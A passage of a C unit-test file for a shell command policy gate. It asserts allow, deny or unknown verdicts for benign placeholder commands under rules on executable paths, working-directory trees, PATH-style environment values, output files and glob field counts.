  check(gate, "'/toolchain/bin//./worker'", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command /toolchain/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -p /toolchain/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exec /toolchain/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PATH=/toolchain/bin worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4873);
  check(gate, "command -p worker", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4873);
  check(gate, "./worker", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4873);
  check(gate, "builtin printf", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4873);
  check(gate, "/toolchain/binary/worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4873);
  check(gate, "/toolchain/bin", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4873);
  check(gate, "/toolchain/bin/worker/", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4873);
  check(gate, "/toolchain/bin/worker/.", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4873);
  check(gate, "/toolchain/bin/alias/../worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4873);
  check(gate, "command -v /toolchain/bin/worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4873);
  check(gate, "\"$program\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4873);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4873);
  sg_effect_rule_t invalid = rule;
  invalid.first.path = "/toolchain/../bin";
  invalid.first.path_length = sizeof("/toolchain/../bin") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "/toolchain/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(owner);
}

static void test_exact_executable_request(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("/project/bin/worker");
  add_command_pattern(commands, "./bin/worker");
  add_command_pattern(commands, "./worker");
  add_command_pattern(commands, "/project/bin/other");
  add_command_pattern(commands, "/project/bin/worker/");
  add_command_pattern(commands, "command -- /project/bin/worker");
  add_command_pattern(commands, "worker");
  add_command_pattern(commands, "cd ./bin");
  add_command_pattern(commands, "cd bin");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  /* Exclude the directory-setup command from the executable selector. */
  st_policy_t *subject = command_policy("/project/bin/worker");
  add_command_pattern(subject, "/project/bin/other");
  add_command_pattern(subject, "/project/bin/worker/");
  add_command_pattern(subject, "./bin/worker");
  add_command_pattern(subject, "./worker");
  add_command_pattern(subject, "worker");
  add_command_pattern(subject, "command -- /project/bin/worker");
  sg_effect_rule_t rule = {
      .id = 60603,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_EXPLICIT_EXECUTABLE_PATH_IS,
                .path = "/project/bin/worker",
                .path_length = sizeof("/project/bin/worker") - 1,
                .owner_policy = subject},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "/project/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "./bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- /project/bin/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./bin && ./worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "CDPATH= cd bin && ./worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd bin && ./worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60603);
  check(gate, "cd ./bin; ./worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60603);
  check(gate, "/project/bin/other", SG_EFFECT_MATCH, SG_VERDICT_DENY, 60603);
  check(gate, "/project/bin/worker/", SG_EFFECT_MATCH, SG_VERDICT_DENY, 60603);
  check(gate, "worker", SG_EFFECT_MATCH, SG_VERDICT_DENY, 60603);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd ./bin; ./worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "/project/bin/other", SG_EFFECT_MATCH, SG_VERDICT_DENY, 60603);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_explicit_relative_executable_request(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("./worker");
  const char *selected[] = {"./toolchain/worker",
                            "./toolchain/nested/worker",
                            "./toolchain/alias/../worker",
                            "./toolchain/worker/",
                            "/project/toolchain",
                            "worker",
                            "command *",
                            "command -v *",
                            "builtin *",
                            "exec *"};
  for (size_t i = 0; i < sizeof selected / sizeof *selected; ++i)
    add_command_pattern(owner, selected[i]);
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4913,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_EXPLICIT_EXECUTABLE_PATH_IN_TREE,
                .path = "/project/toolchain",
                .path_length = sizeof("/project/toolchain") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "./toolchain/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command ./toolchain/nested/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exec ./toolchain/worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PATH=/toolchain/bin worker", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4913);
  check(gate, "./toolchain/worker/", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4913);
  check(gate, "./toolchain/alias/../worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4913);
  check(gate, "command -v ./worker", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4913);
  check(gate, "builtin printf", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4913);
  check(gate, "./worker", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4913);
  check(gate, "cd /project/toolchain && ./worker", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /project/toolchain; ./worker", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4913);
  check(gate, "/project/toolchain", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4913);
  sg_gate_free(gate);
  st_policy_free(owner);
}

static void test_cwd_tree_request(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("clean");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4914,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_CWD_IN_TREE,
                .path = "/project",
                .path_length = sizeof("/project") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "clean", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /project/build && clean", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd /project-other && clean", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4914);
  check(gate, "cd /project-other; clean", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4914);
  rule.first.kind = SG_EFFECT_CWD_OUTSIDE_TREE;
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd /project-other && clean", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4914);
  check(gate, "cd /project-other; clean", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.path = "/project/../project";
  rule.first.path_length = sizeof("/project/../project") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(owner);
}

static void test_cwd_within_launch_environment_workspace(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("worker");
  st_policy_t *commands = command_policy("worker");
  add_command_pattern(commands, "cd *");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "unset * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60137,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_CWD_IN_ENV_TREE,
                .environment_name = "JOB_ROOT",
                .environment_name_length = sizeof("JOB_ROOT") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate, "JOB_ROOT=/project worker", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export JOB_ROOT=/project/jobs && cd ./jobs/build && worker",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "export JOB_ROOT=/project/jobs && cd ./jobs-other && worker",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60137);
  check_with_limits(gate,
                    "export JOB_ROOT=/outside && JOB_ROOT=/project worker",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "JOB_ROOT=relative worker", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 60137);
  check_with_limits(gate, "unset -v JOB_ROOT && worker", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60137);
  check_with_limits(gate, "worker", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    60137);
  check_with_limits(gate, "cd ./jobs && JOB_ROOT=$root worker", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60137);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "JOB_ROOT=/outside worker", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 60137);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_launch_files_under_effective_workspace(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("emit_fixture *");
  st_policy_t *commands = command_policy("emit_fixture *");
  add_command_pattern(commands, "cd *");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "export *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("emit_fixture"),
      .argument = 1,
      .file_prefix = OPERAND_TEXT("--output="),
  };
  sg_effect_rule_t rules[] = {
      {.id = 60140,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_IN_ENV_TREE,
                 .environment_name = "JOB_ROOT",
                 .environment_name_length = sizeof("JOB_ROOT") - 1u,
                 .owner_policy = owner,
                 .operand_model = &model}},
      {.id = 60141,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_ENV_TREE,
                 .output_descriptor = 2,
                 .environment_name = "JOB_ROOT",
                 .environment_name_length = sizeof("JOB_ROOT") - 1u,
                 .owner_policy = owner}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  limits.capture_launch_output_files = true;
  check_with_limits(
      gate,
      "cd ./stage && JOB_ROOT=/project/stage emit_fixture --output=a 2>log",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "JOB_ROOT=/project/stage emit_fixture --output=elsewhere 2>stage/log",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60140);
  check_with_limits(
      gate,
      "JOB_ROOT=/project/stage emit_fixture --output=stage/a 2>stage2/log",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60141);
  check_with_limits(gate,
                    "exec 3>stage/log && cd ./stage && "
                    "JOB_ROOT=/project/stage emit_fixture --output=a 2>&3",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export JOB_ROOT=/project/stage && emit_fixture "
                    "--output=stage/a 2>stage/log",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate, "JOB_ROOT=/project/stage emit_fixture --output=stage/a 2>&1",
      &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60141);
  rules[1].first.output_descriptor = 4;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_declared_file_tail_under_effective_workspace(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *owner = command_policy("clean_paths -- * *");
  st_policy_t *commands = command_policy("clean_paths -- * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "exit 1");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("clean_paths"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 60144,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_TAIL_IN_ENV_TREE,
                .environment_name = "JOB_ROOT",
                .environment_name_length = sizeof("JOB_ROOT") - 1u,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate,
                    "JOB_ROOT=/project/job clean_paths -- job/a job/sub/b",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "JOB_ROOT=/project/job clean_paths -- job/a job2/b",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60144);
  check_with_limits(gate, "JOB_ROOT=/project/job clean_paths -- job/a job/../x",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60144);
  const char *rejected = "if probe; then export JOB_ROOT=/project/a || exit 1; "
                         "else export JOB_ROOT=/project/b || exit 1; fi; "
                         "clean_paths -- a/item b/item";
  check_with_limits(gate, rejected, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    60144);
  check_with_limits(gate,
                    "if probe; then export JOB_ROOT=/project || exit 1; "
                    "else export JOB_ROOT=/project/a || exit 1; fi; "
                    "clean_paths -- a/item b/item",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60144);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, rejected, &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    60144);
  check_with_limits(gate, "clean_paths -- a/item b/item", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_inherited_environment_value_alternatives(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *owner = command_policy("worker");
  st_policy_t *commands = command_policy("worker");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "export *");
  add_command_pattern(commands, "unset * *");
  add_command_pattern(commands, "exit 1");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60138,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_PATH_LIST_IN_TREE,
                .environment_assignment = "TOOL_PATH=/approved",
                .environment_assignment_length =
                    sizeof("TOOL_PATH=/approved") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  const char *allowed =
      "if probe; then export TOOL_PATH=/approved/a || exit 1; "
      "else export TOOL_PATH=/approved/b || exit 1; fi; worker";
  check_with_limits(gate, allowed, &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export TOOL_PATH=/approved/a || exit 1; "
                    "else export TOOL_PATH=/outside || exit 1; fi; worker",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60138);
  check_with_limits(gate,
                    "if probe; then export TOOL_PATH=/wrong/a || exit 1; "
                    "else export TOOL_PATH=/outside || exit 1; fi; worker",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60138);
  check_with_limits(gate,
                    "if probe; then export TOOL_PATH=/approved/a || exit 1; "
                    "else unset -v TOOL_PATH || exit 1; fi; worker",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60138);
  const char *over_capacity =
      "if probe; then export TOOL_PATH=/approved/a || exit 1; "
      "elif probe; then export TOOL_PATH=/approved/b || exit 1; "
      "elif probe; then export TOOL_PATH=/approved/c || exit 1; "
      "elif probe; then export TOOL_PATH=/approved/d || exit 1; "
      "else export TOOL_PATH=/approved/e || exit 1; fi; worker";
  check_with_limits(gate, over_capacity, &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 60138);
  sg_effect_rule_t both[] = {rule, rule};
  both[0].id = 60139;
  both[0].outcome = SG_VERDICT_REVIEW;
  both[1].first.kind = SG_EFFECT_COMMAND_ENV_ABSENT;
  both[1].first.environment_name = "TOOL_PATH";
  both[1].first.environment_name_length = sizeof("TOOL_PATH") - 1u;
  both[1].action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, both, 2) == SG_OK);
  check_with_limits(gate, over_capacity, &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 60138);
  rule.first.kind = SG_EFFECT_COMMAND_ENV_EFFECTIVE_PRECEDENCE_IN_SET;
  rule.first.environment_precedence =
      "TOOL_MODE:DEFAULT_MODE=6:modern,6:strict,";
  rule.first.environment_precedence_length =
      sizeof("TOOL_MODE:DEFAULT_MODE=6:modern,6:strict,") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate,
                    "if probe; then export TOOL_MODE=modern || exit 1; "
                    "else export TOOL_MODE=strict || exit 1; fi; worker",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export DEFAULT_MODE=modern || exit 1; "
                    "if probe; then export TOOL_MODE=strict || exit 1; "
                    "else unset -v TOOL_MODE || exit 1; fi; worker",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "export DEFAULT_MODE=legacy || exit 1; "
                    "if probe; then export TOOL_MODE=strict || exit 1; "
                    "else export TOOL_MODE= || exit 1; fi; worker",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60138);
  check_with_limits(gate,
                    "export DEFAULT_MODE=legacy || exit 1; "
                    "if probe; then export TOOL_MODE=old || exit 1; "
                    "else export TOOL_MODE= || exit 1; fi; worker",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60138);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_launch_path_environment_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("worker");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 4915,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ENV_PATH_LIST_IN_TREE,
                .environment_assignment = "PATH=/toolchain",
                .environment_assignment_length = sizeof("PATH=/toolchain") - 1u,
                .owner_policy = owner},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  const char *allowed[] = {
      "PATH=/toolchain worker",
      "PATH=/toolchain/tools:/toolchain/bin worker",
      "export PATH=/outside && PATH=/toolchain/bin worker",
  };
  for (size_t i = 0; i < sizeof allowed / sizeof *allowed; ++i)
    check_with_limits(gate, allowed[i], &limits, SG_EFFECT_NO_MATCH, 0, 0);
  const char *denied[] = {
      "PATH=/toolchainish worker",
      "PATH=/toolchain/bin:/outside worker",
      "PATH=/toolchain/bin:/toolchain/../outside worker",
      "PATH=/toolchain//bin worker",
      "PATH=/toolchain/bin: worker",
      "PATH=:/toolchain/bin worker",
      "PATH=/toolchain/bin::/toolchain/lib worker",
      "PATH=relative worker",
      "PATH= worker",
  };
  for (size_t i = 0; i < sizeof denied / sizeof *denied; ++i)
    check_with_limits(gate, denied[i], &limits, SG_EFFECT_MATCH,
                      SG_VERDICT_DENY, 4915);
  check_with_limits(gate, "worker", &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
                    4915);
  check_with_limits(gate, "export PATH=/toolchain/bin && PATH=$x worker",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4915);
  check_with_limits(gate, "export PATH=/toolchain/bin && worker", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4915);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker", &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PATH=/outside worker", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 4915);
  rule.action = SG_EFFECT_REQUIRE;
  rule.first.environment_assignment = "TOOL_PATH=/toolchain";
  rule.first.environment_assignment_length =
      sizeof("TOOL_PATH=/toolchain") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "export TOOL_PATH=/toolchain/bin && worker", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "unset -v TOOL_PATH && worker", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4915);
  check_with_limits(gate,
                    "export TOOL_PATH=/toolchain/bin && TOOL_PATH=$x worker",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4915);
  sg_gate_free(gate);
  st_policy_free(owner);
}

static void test_declared_source_fields(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_GLOBS) == SG_OK);
  st_policy_t *shape = command_policy("catalog_fixture tail");
  add_command_pattern(shape, "catalog_fixture * tail");
  add_command_pattern(shape, "catalog_fixture * * tail");
  add_command_pattern(shape, "catalog_fixture * * * tail");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("catalog_fixture"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 840,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .join = 0,
      .first = {.kind = SG_EFFECT_COMMAND_WORD_FIELDS,
                .minimum_fields = 1,
                .maximum_fields = SIZE_MAX,
                .owner_policy = shape,
                .operand_model = &model},
  };
  const char glob[] = "catalog_fixture ./*.fixture tail";
  size_t bytes = sg_gate_evaluate_size_hint(160);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  glob_fields_fixture_t fields = {.fields = "11:./a.fixture,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_fixture_glob, &fields) ==
        SG_OK);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(fields.calls == 1);
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  CHECK(fields.calls == 2);
  fields.fields = NULL;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 840);
  CHECK(fields.calls == 3);
  rule.first.minimum_fields = 0;
  rule.first.maximum_fields = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.fields = "11:./a.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 840);
  rule.first.minimum_fields = rule.first.maximum_fields = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 840);
  model.source_spelling =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  model.literal_fallback =
      (sg_effect_operand_bytes_t)OPERAND_TEXT("./*.fixture");
  rule.first.maximum_fields = SIZE_MAX;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  fields.fields = "11:./*.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 840);
  fields.fields = "11:./a.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.fields = NULL;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_MATCH, 840);
  unsigned calls = fields.calls;
  check_source_fields(gate, "catalog_fixture './*.fixture' tail", buffer, bytes,
                      SG_EFFECT_UNKNOWN, 840);
  check_source_fields(gate, "catalog_fixture \"./*.fixture\" tail", buffer,
                      bytes, SG_EFFECT_UNKNOWN, 840);
  CHECK(fields.calls == calls);
  fields.unresolved = true;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 840);
  CHECK(fields.calls == calls + 1);
  fields.unresolved = false;
  model.from_end = true;
  model.argument = 1;
  fields.fields = "11:./a.fixture,11:./b.fixture,";
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  model.argument = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 840);
  model.from_end = false;
  model.argument = 1;
  st_policy_t *singleton_shape = command_policy("catalog_fixture * tail");
  model.shape_policy = singleton_shape;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  fields.fields = NULL;
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_UNKNOWN, 840);
  fields.fields = "11:./a.fixture,";
  check_source_fields(gate, glob, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  model.shape_policy = shape;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(singleton_shape);
  sg_effect_rule_t batch[] = {rule, rule, rule};
  batch[0].id = 841;
  batch[1].id = 842;
  batch[2].id = 843;
  batch[2].first.maximum_fields = 1;
